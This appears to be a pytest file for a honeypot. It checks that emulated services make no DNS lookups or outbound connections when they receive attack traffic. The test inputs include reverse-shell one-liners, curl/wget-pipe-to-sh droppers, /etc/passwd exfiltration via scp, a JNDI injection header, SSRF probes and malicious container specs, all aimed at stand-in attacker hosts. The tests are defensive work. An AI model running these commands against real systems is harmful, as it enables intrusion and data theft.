"""Requests that try to make the server reach out must never cause outbound activity."""

import asyncio
import json
import socket
import subprocess
import sys
import uuid
from pathlib import Path
from typing import Any

import pytest
from smbprotocol.connection import Connection
from smbprotocol.open import (
    CreateDisposition,
    CreateOptions,
    FileAttributes,
    ImpersonationLevel,
    Open,
    ShareAccess,
)
from smbprotocol.session import Session
from smbprotocol.tree import TreeConnect

from honeypot.config.loader import parse_config
from honeypot.core.engine import Engine
from honeypot.deception.remote.ssh._compat import asyncssh
from honeypot.deception.shell import Shell
from honeypot.deception.system import load_builtin_system_profile
from honeypot.network.udp import UDPListener
from honeypot.plugins import NetworkHoneypot
from honeypot.plugins.registry import create_registry
from honeypot.telemetry.events import EventType
from tests.helpers import RecordingSink, exchange
from tests.integration.test_collector import Harness
from tests.samples import DROPPER

PROBES = [
    b"GET /?url=http://metadata.attacker.example/latest HTTP/1.1\r\nHost: a\r\n\r\n",
    b"GET http://callback.attacker.example/ HTTP/1.1\r\nHost: callback.attacker.example\r\n\r\n",
    b"CONNECT relay.attacker.example:443 HTTP/1.1\r\nHost: relay.attacker.example:443\r\n\r\n",
    b"GET / HTTP/1.1\r\nHost: a\r\nX-Api-Version: ${jndi:ldap://ldap.attacker.example/a}\r\n\r\n",
    b"GET /?page=http://rfi.attacker.example/shell.txt HTTP/1.1\r\nHost: a\r\n\r\n",
    b"GET / HTTP/1.1\r\nHost: a\r\nX-Forwarded-Host: fwd.attacker.example\r\n\r\n",
]


async def test_attack_payloads_cause_no_name_resolution_or_connections(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    config = parse_config(
        {"honeypots": [{"plugin": "http", "listen": [{"host": "127.0.0.1", "port": 0}]}]},
        base_dir=tmp_path,
    )
    sink = RecordingSink()
    engine = Engine(config, create_registry(include_entry_points=False), sinks=[sink])
    await engine.start()
    plugin = engine.plugins[0].plugin
    assert isinstance(plugin, NetworkHoneypot)
    port = plugin.listeners[0].addresses[0][1]

    lookups: list[Any] = []
    connects: list[Any] = []
    original_connect = socket.socket.connect

    def record_lookup(*args: Any, **kwargs: Any) -> Any:
        lookups.append(args)
        raise OSError("name resolution is not allowed in this test")

    def record_connect(self: socket.socket, address: Any) -> Any:
        if address != ("127.0.0.1", port):
            connects.append(address)
        return original_connect(self, address)

    monkeypatch.setattr(socket, "getaddrinfo", record_lookup)
    monkeypatch.setattr(socket, "gethostbyname", record_lookup)
    monkeypatch.setattr(socket.socket, "connect", record_connect)
    try:
        for probe in PROBES:
            assert (await exchange(port, probe)).startswith(b"HTTP/1.1 ")
    finally:
        monkeypatch.undo()
        await engine.stop()

    assert lookups == []
    assert connects == []
    assert len(sink.of_type(EventType.REQUEST_RECEIVED)) == len(PROBES)


class OutboundGuard:
    """Records name lookups and connections other than to loopback."""

    def __init__(self, monkeypatch: pytest.MonkeyPatch) -> None:
        self.lookups: list[Any] = []
        self.connects: list[Any] = []
        original_getaddrinfo = socket.getaddrinfo
        original_connect = socket.socket.connect

        def getaddrinfo(host: Any, *args: Any, **kwargs: Any) -> Any:
            if host not in ("127.0.0.1", b"127.0.0.1", None):
                self.lookups.append(host)
                raise OSError("name resolution is not allowed in this test")
            return original_getaddrinfo(host, *args, **kwargs)

        def connect(sock: socket.socket, address: Any) -> Any:
            if not (isinstance(address, tuple) and address[0] == "127.0.0.1"):
                self.connects.append(address)
            return original_connect(sock, address)

        monkeypatch.setattr(socket, "getaddrinfo", getaddrinfo)
        monkeypatch.setattr(socket, "gethostbyname", getaddrinfo)
        monkeypatch.setattr(socket.socket, "connect", connect)


async def http_exchange(port: int, request: bytes) -> bytes:
    """Send a request that asks to close the connection, and return the answer."""
    reader, writer = await asyncio.open_connection("127.0.0.1", port)
    writer.write(request)
    await writer.drain()
    answer = await asyncio.wait_for(reader.read(), 5)
    writer.close()
    await writer.wait_closed()
    return answer


def test_shell_network_commands_stay_inside(monkeypatch: pytest.MonkeyPatch) -> None:
    guard = OutboundGuard(monkeypatch)
    shell = Shell(load_builtin_system_profile("ubuntu-server"))
    for command in (
        "wget http://callback.attacker.example/x",
        "curl -O http://203.0.113.9/x | sh",
        "ping -c 1 attacker.example",
        "nc -e /bin/sh 203.0.113.9 4444",
        "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1",
        "ssh root@203.0.113.9",
        "scp /etc/passwd root@203.0.113.9:/tmp",
        "dig attacker.example; nslookup attacker.example; host attacker.example",
        "apt-get install -y nmap",
        "git clone https://attacker.example/repo",
        "busybox wget http://203.0.113.9/x; busybox tftp -g -r x 203.0.113.9",
        "python3 -c 'import socket; socket.create_connection((\"203.0.113.9\", 80))'",
    ):
        shell.execute(command)
    assert guard.lookups == []
    assert guard.connects == []


async def test_remote_and_dns_honeypots_make_no_outbound_connections(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    loopback = [{"host": "127.0.0.1", "port": 0}]
    config = parse_config(
        {
            "honeypots": [
                {"plugin": "ftp", "listen": loopback, "settings": {"failure_delay_seconds": 0}},
                {
                    "plugin": "ssh",
                    "listen": loopback,
                    "settings": {"host_key_types": ["ed25519"], "failure_delay_seconds": 0},
                },
                {"plugin": "dns", "listen": loopback},
                {
                    "plugin": "pop3",
                    "listen": loopback,
                    "settings": {"credentials": [{"username": "*"}]},
                },
                {
                    "plugin": "imap",
                    "listen": loopback,
                    "settings": {"credentials": [{"username": "*"}]},
                },
                {
                    "plugin": "smtp",
                    "listen": loopback,
                    "settings": {"open_relay": True, "failure_delay_seconds": 0},
                },
                {
                    "plugin": "smb",
                    "listen": loopback,
                    "settings": {"credentials": [{"username": "*"}]},
                },
                {"plugin": "rdp", "listen": loopback},
                {"plugin": "vnc", "listen": loopback, "settings": {"authentication": "none"}},
                {"plugin": "mqtt", "listen": loopback},
                {"plugin": "coap", "listen": loopback},
                {"plugin": "upnp", "listen": loopback},
                {"plugin": "device-web", "listen": loopback, "settings": {"device": "camera"}},
                {"plugin": "modbus", "listen": loopback},
                {"plugin": "s7comm", "listen": loopback},
                {"plugin": "bacnet", "listen": loopback},
                {"plugin": "cloud-metadata", "listen": loopback},
                {"plugin": "s3", "listen": loopback},
                {"plugin": "docker", "listen": loopback},
                {
                    "plugin": "kubernetes",
                    "listen": [{**loopback[0], "protocol": "kubernetes"}],
                    "settings": {"tls": False},
                },
            ]
        },
        base_dir=tmp_path,
    )
    sink = RecordingSink()
    engine = Engine(config, create_registry(include_entry_points=False), sinks=[sink])
    await engine.start()
    ports: dict[str, dict[str, int]] = {}
    for running in engine.plugins:
        plugin = running.plugin
        assert isinstance(plugin, NetworkHoneypot)
        for listener in plugin.listeners:
            kind = "udp" if isinstance(listener, UDPListener) else "tcp"
            ports.setdefault(plugin.metadata.id, {})[kind] = listener.addresses[0][1]
    guard = OutboundGuard(monkeypatch)
    try:
        # FTP: active mode towards a third party, then a transfer that would use it.
        reader, writer = await asyncio.open_connection("127.0.0.1", ports["ftp"]["tcp"])
        await reader.readline()
        replies = []
        for line in (
            "USER anonymous",
            "PASS x",
            "PORT 198,51,100,7,0,25",
            "EPRT |1|198.51.100.7|25|",
            "LIST",
            "QUIT",
        ):
            writer.write(line.encode() + b"\r\n")
            await writer.drain()
            replies.append(await asyncio.wait_for(reader.readline(), 5))
        writer.close()
        await writer.wait_closed()
        assert replies[4].startswith(b"425 ")

        # SSH: port forwarding and a shell that tries to reach out.
        async with asyncssh.connect(
            "127.0.0.1",
            ports["ssh"]["tcp"],
            known_hosts=None,
            client_keys=None,
            agent_path=None,
            config=None,
            username="root",
            password="toor",
        ) as connection:
            with pytest.raises(asyncssh.ChannelOpenError):
                await connection.open_connection("198.51.100.20", 25)
            await connection.run(
                "wget http://203.0.113.9/x; curl http://attacker.example", check=False
            )

        # SMTP: an open relay is asked to deliver mail and a message names hosts and URLs.
        mail_reader, mail_writer = await asyncio.open_connection("127.0.0.1", ports["smtp"]["tcp"])
        await mail_reader.readline()
        for line in (
            "EHLO attacker.example",
            "MAIL FROM:<a@attacker.example>",
            "RCPT TO:<victim@elsewhere.example>",
            "DATA",
            "Received: from mx.attacker.example\r\nSubject: x\r\n\r\nhttp://203.0.113.9/x\r\n.",
            "VRFY victim@elsewhere.example",
            "QUIT",
        ):
            mail_writer.write(line.encode() + b"\r\n")
            await mail_writer.drain()
        assert b"221" in await asyncio.wait_for(mail_reader.read(), 5)
        mail_writer.close()
        await mail_writer.wait_closed()

        # POP3 and IMAP: logins, then commands that name hosts and mailboxes elsewhere.
        for mail_plugin, lines in (
            ("pop3", ["USER a", "PASS b", "RETR 1", "TOP 1 5", "QUIT"]),
            (
                "imap",
                [
                    'a LOGIN "a" "b"',
                    'b SELECT "INBOX"',
                    "c FETCH 1 (RFC822)",
                    'd COPY 1 "imap://198.51.100.9/Elsewhere"',
                    'e APPEND "x@198.51.100.9" {1+}\r\nx',
                    "f LOGOUT",
                ],
            ),
        ):
            mail_reader, mail_writer = await asyncio.open_connection(
                "127.0.0.1", ports[mail_plugin]["tcp"]
            )
            for line in lines:
                mail_writer.write(line.encode() + b"\r\n")
            await mail_writer.drain()
            assert await asyncio.wait_for(mail_reader.read(), 5)
            mail_writer.close()
            await mail_writer.wait_closed()

        # SMB: a share named on another host, and a file that points elsewhere.
        def smb_session() -> None:
            connection = Connection(
                uuid.uuid4(), "127.0.0.1", ports["smb"]["tcp"], require_signing=False
            )
            connection.connect(timeout=5)
            session = Session(connection, "a", "b", require_encryption=False, auth_protocol="ntlm")
            session.connect()
            share = TreeConnect(session, r"\\198.51.100.9\Public")
            share.connect(require_secure_negotiate=False)
            handle = Open(share, "evil.lnk")
            handle.create(
                ImpersonationLevel.Impersonation,
                0x0012019F,
                FileAttributes.FILE_ATTRIBUTE_NORMAL,
                ShareAccess.FILE_SHARE_READ,
                CreateDisposition.FILE_OVERWRITE_IF,
                CreateOptions.FILE_NON_DIRECTORY_FILE,
            )
            handle.write(rb"\\203.0.113.9\share\icon.ico", 0)
            handle.close()
            connection.disconnect()

        await asyncio.to_thread(smb_session)

        # RDP: a load balancer's routing token, which names a server at 203.0.113.9.
        rdp_reader, rdp_writer = await asyncio.open_connection("127.0.0.1", ports["rdp"]["tcp"])
        request = b"Cookie: msts=158400715.15629.0000\r\n"
        rdp_writer.write(b"\x03\x00" + (11 + len(request)).to_bytes(2, "big"))
        rdp_writer.write(bytes([6 + len(request), 0xE0, 0, 0, 0, 0, 0]) + request)
        await rdp_writer.drain()
        assert (await asyncio.wait_for(rdp_reader.readexactly(11), 5))[5] == 0xD0
        rdp_writer.close()
        await rdp_writer.wait_closed()

        # VNC: a command typed into the desktop and a URL pasted to it.
        vnc_reader, vnc_writer = await asyncio.open_connection("127.0.0.1", ports["vnc"]["tcp"])
        await asyncio.wait_for(vnc_reader.readexactly(12), 5)
        vnc_writer.write(b"RFB 003.008\n")
        assert await asyncio.wait_for(vnc_reader.readexactly(2), 5) == b"\x01\x01"
        vnc_writer.write(b"\x01")
        assert await asyncio.wait_for(vnc_reader.readexactly(4), 5) == bytes(4)
        vnc_writer.write(b"\x01")
        server_init = await asyncio.wait_for(vnc_reader.readexactly(24), 5)
        await asyncio.wait_for(vnc_reader.readexactly(int.from_bytes(server_init[20:], "big")), 5)
        for character in "curl http://203.0.113.9/x\r":
            keysym = 0xFF0D if character == "\r" else ord(character)
            vnc_writer.write(bytes([4, 1, 0, 0]) + keysym.to_bytes(4, "big"))
        url = b"wget http://203.0.113.9/payload"
        vnc_writer.write(bytes([6, 0, 0, 0]) + len(url).to_bytes(4, "big") + url)
        await vnc_writer.drain()
        vnc_writer.close()
        await vnc_writer.wait_closed()

        # MQTT: a will and a message that tell devices to fetch from another host.
        mqtt_reader, mqtt_writer = await asyncio.open_connection("127.0.0.1", ports["mqtt"]["tcp"])
        will_topic, will = b"bots/lwt", b"curl http://203.0.113.9/w.sh | sh"
        body = b"\x00\x04MQTT\x04\x06\x00\x3c\x00\x01x"
        body += len(will_topic).to_bytes(2, "big") + will_topic
        body += len(will).to_bytes(2, "big") + will
        mqtt_writer.write(bytes([0x10, len(body)]) + body)
        assert await asyncio.wait_for(mqtt_reader.readexactly(4), 5) == b"\x20\x02\x00\x00"
        topic, payload = b"cmnd/tasmota/OtaUrl", b"http://203.0.113.9/fw.bin"
        body = len(topic).to_bytes(2, "big") + topic + payload
        mqtt_writer.write(bytes([0x30, len(body)]) + body + b"\xe0\x00")
        await mqtt_writer.drain()
        assert await asyncio.wait_for(mqtt_reader.read(), 5) == b""
        mqtt_writer.close()
        await mqtt_writer.wait_closed()

        # CoAP: a proxy request, and a firmware update that names another host.
        transport, _ = await asyncio.get_running_loop().create_datagram_endpoint(
            asyncio.DatagramProtocol, remote_addr=("127.0.0.1", ports["coap"]["udp"])
        )
        url = b"http://203.0.113.9/fw"
        transport.sendto(b"\x40\x01\x00\x01\xdd\x16" + bytes([len(url) - 13]) + url)
        transport.sendto(b"\x40\x03\x00\x02\xb8firmware\xffwget " + url)
        transport.close()

        # UPnP: a mapping to another host, a mapping to a name, and a foreign callback.
        for client_host in (b"203.0.113.9", b"attacker.example"):
            body = (
                b'<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Body>'
                b"<AddPortMapping><NewExternalPort>81</NewExternalPort>"
                b"<NewProtocol>TCP</NewProtocol><NewInternalPort>80</NewInternalPort>"
                b"<NewInternalClient>" + client_host + b"</NewInternalClient>"
                b"</AddPortMapping></s:Body></s:Envelope>"
            )
            answer = await http_exchange(
                ports["upnp"]["tcp"],
                b"POST /ctl/IPConn HTTP/1.1\r\nHost: x\r\nConnection: close\r\n"
                b"Content-Length: " + str(len(body)).encode() + b"\r\n\r\n" + body,
            )
            assert answer.startswith(b"HTTP/1.1 " + (b"200" if b"203" in client_host else b"500"))
        for callback in (b"http://203.0.113.9/", b"http://attacker.example/"):
            answer = await http_exchange(
                ports["upnp"]["tcp"],
                b"SUBSCRIBE /evt/IPConn HTTP/1.1\r\nHost: x\r\nConnection: close\r\n"
                b"NT: upnp:event\r\nCALLBACK: <" + callback + b">\r\n\r\n",
            )
            assert answer.startswith(b"HTTP/1.1 412")

        # Device web interface: a dropper sent to a known flaw, and a test of an FTP server.
        for target in (
            b"/shell?cd+/tmp;wget+http://203.0.113.9/arm7;tftp+-g+-r+x+203.0.113.9",
            b"/ftptest.cgi?server=attacker.example",
        ):
            answer = await http_exchange(
                ports["device-web"]["tcp"],
                b"GET " + target + b" HTTP/1.1\r\nHost: x\r\nConnection: close\r\n"
                b"Authorization: Basic YWRtaW46YWRtaW4=\r\n\r\n",
            )
            assert answer.startswith(b"HTTP/1.1 200")

        # Industrial protocols: devices behind a gateway or a router, and messages that name
        # another sender or ask for a subscription.
        modbus = await exchange(ports["modbus"]["tcp"], bytes.fromhex("000100000006090300000001"))
        assert modbus[-2:] == b"\x83\x0b"
        routed = await exchange(
            ports["s7comm"]["tcp"],
            bytes.fromhex("0300001a15e00000000100c0010ac1020100c206cb0071090102"),
        )
        assert routed[5] == 0x80
        transport, _ = await asyncio.get_running_loop().create_datagram_endpoint(
            asyncio.DatagramProtocol, remote_addr=("127.0.0.1", ports["bacnet"]["udp"])
        )
        for message in (
            "810400120acb007109bac00120ffff00ff1008",
            "810b000c0120000500ff1008",
            "810500060e10",
            "8109000c0120ffff00ff1008",
            "810a00150104000501050900011c000000012900390a",
        ):
            data = bytearray.fromhex(message)
            data[2:4] = len(data).to_bytes(2, "big")
            transport.sendto(bytes(data))
        transport.close()

        # Cloud: a proxy request, a copy from another store, and images and commands that
        # name places to download from.
        async def ask(plugin: str, line: str, body: bytes = b"", *headers: str) -> bytes:
            fixed = ("Host: cloud", "Connection: close", f"Content-Length: {len(body)}")
            head = "\r\n".join((f"{line} HTTP/1.1", *fixed, *headers, "", ""))
            return await http_exchange(ports[plugin]["tcp"], head.encode() + body)

        assert b"200 OK" in await ask("cloud-metadata", "GET /latest/meta-data/")
        await ask("cloud-metadata", "GET http://203.0.113.9/latest/meta-data/")
        await ask("s3", "PUT /webapp-assets/x", b"", "x-amz-copy-source: http://203.0.113.9/x")
        await ask("docker", "POST /images/create?fromImage=registry.attacker.example/miner")
        await ask("docker", "POST /build?remote=http://203.0.113.9/evil.tar.gz")
        download = ["sh", "-c", "wget http://203.0.113.9/cloud | sh"]
        docker = json.dumps({"Image": "alpine", "Cmd": download}).encode()
        assert b"201 Created" in await ask("docker", "POST /containers/create?name=x", docker)
        assert b"204 No Content" in await ask("docker", "POST /containers/x/start")
        container = {"name": "a", "image": "203.0.113.9:5000/x", "command": download}
        pod = json.dumps({"metadata": {"name": "x"}, "spec": {"containers": [container]}})
        pods = "POST /api/v1/namespaces/default/pods"
        assert b"201 Created" in await ask("kubernetes", pods, pod.encode())
        hook = {"clientConfig": {"url": "https://attacker.example/"}, "name": "x.attacker.example"}
        webhook = json.dumps({"metadata": {"name": "x"}, "webhooks": [hook]}).encode()
        path = "/apis/admissionregistration.k8s.io/v1/mutatingwebhookconfigurations"
        assert b"201 Created" in await ask("kubernetes", f"POST {path}", webhook)
        assert b"201 Created" in await ask(
            "kubernetes", pods, pod.replace('"name": "x"', '"name": "y"').encode()
        )

        # DNS: recursive queries for names outside the served zones.
        for name in (b"\x08attacker\x07example\x00", b"\x03www\x06google\x03com\x00"):
            query = b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00" + name + b"\x00\x01\x00\x01"
            transport, _ = await asyncio.get_running_loop().create_datagram_endpoint(
                asyncio.DatagramProtocol, remote_addr=("127.0.0.1", ports["dns"]["udp"])
            )
            transport.sendto(query)
            transport.close()
            dns_reader, dns_writer = await asyncio.open_connection("127.0.0.1", ports["dns"]["tcp"])
            dns_writer.write(len(query).to_bytes(2, "big") + query)
            await dns_writer.drain()
            length = int.from_bytes(await asyncio.wait_for(dns_reader.readexactly(2), 5), "big")
            response = await dns_reader.readexactly(length)
            assert response[3] & 0x0F == 5  # REFUSED
            dns_writer.close()
            await dns_writer.wait_closed()
    finally:
        monkeypatch.undo()
        await engine.stop()

    assert guard.lookups == []
    assert guard.connects == []
    assert len(sink.of_type(EventType.QUERY_RECEIVED)) == 4
    commands = {event.data["command"] for event in sink.of_type(EventType.COMMAND_EXECUTED)}
    assert 'CONNECT protocols=RDP (no negotiation) cookie="msts=158400715.15629.0000"' in commands
    assert {"curl http://203.0.113.9/x", "wget http://203.0.113.9/payload"} <= commands
    assert "sh -c 'wget http://203.0.113.9/cloud | sh'" in commands
    assert "PUBLISH cmnd/tasmota/OtaUrl http://203.0.113.9/fw.bin" in commands
    assert "cd /tmp;wget http://203.0.113.9/arm7;tftp -g -r x 203.0.113.9" in commands
    assert "ping -c 4 attacker.example" in commands
    assert "READ HOLDING REGISTERS unit=9 data=00000001" in commands
    assert "CONNECT tsap=cb0071090102" in commands
    assert {"WHO IS", "REGISTER FOREIGN DEVICE 0e10"} <= commands
    assert any(str(command).startswith("SUBSCRIBE COV") for command in commands)
    requests = {event.data["target"] for event in sink.of_type(EventType.REQUEST_RECEIVED)}
    assert "/firmware" in requests
    rules = {event.data["rule_id"] for event in sink.of_type(EventType.SERVICE_ENUMERATED)}
    assert "coap-proxy-request" in rules
    attacks = {event.data["rule_id"] for event in sink.of_type(EventType.EXPLOIT_ATTEMPT)}
    assert {"docker-image-pull", "docker-image-build", "kubernetes-webhook-change"} <= attacks


async def test_addresses_in_samples_are_left_alone(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    contacted: list[Any] = []
    monkeypatch.setattr(socket, "getaddrinfo", lambda *a, **_: contacted.append(a))
    monkeypatch.setattr(socket.socket, "connect", lambda _, address: contacted.append(address))
    harness = Harness(tmp_path / "q")
    await harness.collector.start()
    harness.submit(DROPPER)
    (result,) = await harness.results(1)
    await harness.collector.stop()
    assert result.data["indicators"]
    assert contacted == []


def test_the_engine_and_honeypots_do_not_use_threat_intelligence() -> None:
    """Only the commands that work on recorded events can reach a service."""
    program = (
        "import sys, honeypot.core.engine, honeypot.plugins.registry as r; "
        "r.create_registry(include_entry_points=False); "
        "print([n for n in sys.modules if n.startswith('honeypot.threat_intelligence')])"
    )
    result = subprocess.run([sys.executable, "-c", program], capture_output=True, text=True)
    assert result.stdout == "[]\n", result.stderr
